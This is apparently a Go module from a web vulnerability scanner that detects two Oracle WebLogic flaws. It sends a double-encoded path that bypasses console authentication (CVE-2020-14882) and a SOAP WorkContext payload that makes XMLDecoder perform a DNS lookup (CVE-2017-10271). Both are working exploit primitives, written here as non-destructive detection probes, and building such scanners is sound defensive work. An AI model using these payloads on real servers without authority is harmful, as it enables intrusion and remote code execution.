package apps

import (
	"bytes"
	"context"
	"net/http"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/oob"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(WebLogic{}) }

const (
	ruleWebLogicConsole = "app.weblogic.cve-2020-14882"
	ruleWebLogicWSAT    = "app.weblogic.cve-2017-10271"
)

// weblogicConsole is the console's portal reached through a
// double-encoded ../ from its unprotected /css/ resources.
const weblogicConsole = "/console/css/%252e%252e%252fconsole.portal"

// WebLogic checks Oracle WebLogic Server for two flaws exploited widely,
// without credentials:
//
//   - CVE-2020-14882 (10.3.6 to 14.1.1, before the October 2020 patches):
//     the administration console's portal is reached through
//     /console/css/%252e%252e%252f, past its authentication; with
//     CVE-2020-14883 that runs code. The probe asks for the console's home
//     page that way (twice: the first answer sets the session): its title
//     and Log Out link are the finding. It reads the page; nothing changes.
//   - CVE-2017-10271 (10.3.6, 12.1.3, 12.2.1.1, 12.2.1.2, before the
//     October 2017 patches): wls-wsat decodes a SOAP header's WorkContext
//     with java.beans.XMLDecoder, which runs what it describes. The probe
//     describes java.net.InetAddress.getByName(<--oob host>): the lookup
//     is certain. Without --oob, a fault that doesn't name the patch's
//     "invalid element" is firm. Nothing else runs.
//
// It runs on WebLogic (its console's login page, or a WebLogic header or
// error page). Validated on 10.3.6 and 12.2.1.3 in test/labs/weblogic.
type WebLogic struct{}

func (WebLogic) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.weblogic",
		Name: "Oracle WebLogic console bypass and wls-wsat XMLDecoder (CVE-2020-14882, CVE-2017-10271)",
		Description: "On WebLogic, asks for the console's home page through /console/css/%252e%252e%252f (served " +
			"signed in: CVE-2020-14882), and sends wls-wsat a WorkContext whose XMLDecoder looks up a host (the --oob " +
			"host: CVE-2017-10271). Reads a page and makes a DNS lookup; nothing else runs.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "weblogic", "java", "rce", "auth", "oob"},
		Rules:         []string{ruleWebLogicConsole, ruleWebLogicWSAT},
	}
}

func (WebLogic) Run(ctx context.Context, env *engine.Env) error {
	weblogic := false
	for _, ex := range pages(env) {
		if strings.Contains(ex.Response.Header.Get("Server"), "WebLogic") || bytes.Contains(ex.Body, []byte("WebLogic Server")) ||
			bytes.Contains(ex.Body, []byte("Error 404--Not Found")) {
			weblogic = true
			break
		}
	}
	if !weblogic {
		login, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/console/login/LoginForm.jsp"}).String())
		if err != nil || !bytes.Contains(login.Body, []byte("WebLogic")) {
			return nil
		}
	}
	weblogicConsoleBypass(ctx, env)
	weblogicWSAT(ctx, env)
	return nil
}

// weblogicConsoleBypass asks for the console's home page through the
// double-encoded path, carrying the session the first answer sets.
func weblogicConsoleBypass(ctx context.Context, env *engine.Env) {
	origin := env.Target.Scheme + "://" + env.Target.Host
	get := func(rawPath string, cookies []*http.Cookie) *httpx.Exchange {
		req, err := http.NewRequestWithContext(ctx, http.MethodGet, origin+"/", nil)
		if err != nil {
			return nil
		}
		path, query, _ := strings.Cut(rawPath, "?")
		req.URL.Opaque, req.URL.RawQuery = path, query // sent as written
		for _, c := range cookies {
			req.AddCookie(c)
		}
		ex, err := env.HTTP.Do(req)
		if err != nil {
			return nil
		}
		return ex
	}
	first := get(weblogicConsole, nil)
	if first == nil || strings.Contains(first.Response.Header.Get("Location"), "LoginForm") {
		return // sent to sign in: not bypassed
	}
	home := weblogicConsole + "?_nfpb=true&_pageLabel=HomePage1"
	ex := get(home, first.Response.Cookies())
	if ex == nil || ex.Response.StatusCode != http.StatusOK || !bytes.Contains(ex.Body, []byte("WLS Console")) ||
		!bytes.Contains(ex.Body, []byte("Log Out")) {
		return
	}
	ev := ex.Evidence()
	ev.Payload = home
	ev.Highlight = "Log Out"
	ev.Data = map[string]string{"shown": "the administration console's home page, signed in (its Log Out link), " +
		"served through /console/css/%252e%252e%252f without credentials"}
	env.Emit(finding.Finding{RuleID: ruleWebLogicConsole, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: origin + "/console/css/", Method: http.MethodGet, Parameter: "path", ParameterIn: "path"},
		Evidence: ev})
}

// wsatEnvelope is a SOAP request whose WorkContext XMLDecoder calls
// InetAddress.getByName(host).
func wsatEnvelope(host string) string {
	return `<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/"><soapenv:Header>` +
		`<work:WorkContext xmlns:work="http://bea.com/2004/06/soap/workarea/"><java version="1.4.0" class="java.beans.XMLDecoder">` +
		`<void class="java.net.InetAddress" method="getByName"><string>` + host + `</string></void>` +
		`</java></work:WorkContext></soapenv:Header><soapenv:Body/></soapenv:Envelope>`
}

func wsatPost(ctx context.Context, env *engine.Env, endpoint, body string) *httpx.Exchange {
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpoint, strings.NewReader(body))
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", "text/xml")
	ex, err := env.HTTP.Do(req)
	if err != nil {
		return nil
	}
	return ex
}

// weblogicWSAT sends wls-wsat the XMLDecoder lookup.
func weblogicWSAT(ctx context.Context, env *engine.Env) {
	endpoint := env.Target.ResolveReference(&url.URL{Path: "/wls-wsat/CoordinatorPortType"}).String()
	// A host under .invalid first: nothing is looked up, and the answer
	// says whether the patch refuses the element.
	ex := wsatPost(ctx, env, endpoint, wsatEnvelope("yawast.invalid"))
	if ex == nil || !bytes.Contains(ex.Body, []byte("faultstring")) || bytes.Contains(bytes.ToLower(ex.Body), []byte("invalid element")) {
		return // no wls-wsat, or patched
	}
	loc := finding.Location{URL: endpoint, Method: http.MethodPost, Parameter: "WorkContext", ParameterIn: "body"}
	if env.Settings.OOB != nil {
		sent := &inject.OOBProbe{}
		var payload string
		host, ok := env.OOBHost(func(is []oob.Interaction) (finding.Finding, bool) {
			return finding.Finding{RuleID: ruleWebLogicWSAT, Confidence: finding.ConfidenceCertain, Location: loc,
				Evidence: inject.OOBEvidence(sent, payload, is, map[string]string{
					"call": "java.net.InetAddress.getByName, described in the WorkContext and run by XMLDecoder",
				})}, true
		})
		if ok {
			payload = wsatEnvelope(host)
			sent.Sent(wsatPost(ctx, env, endpoint, payload))
			return // the lookup reports it
		}
	}
	ev := ex.Evidence()
	ev.Payload = wsatEnvelope("yawast.invalid")
	ev.Highlight = "faultstring"
	ev.Data = map[string]string{"shown": "wls-wsat took an XMLDecoder WorkContext with a <void> call, which the " +
		"October 2017 patch refuses (\"invalid element\")", "note": "--oob confirms it, with a DNS lookup XMLDecoder makes"}
	env.Emit(finding.Finding{RuleID: ruleWebLogicWSAT, Confidence: finding.ConfidenceFirm, Location: loc, Evidence: ev})
}
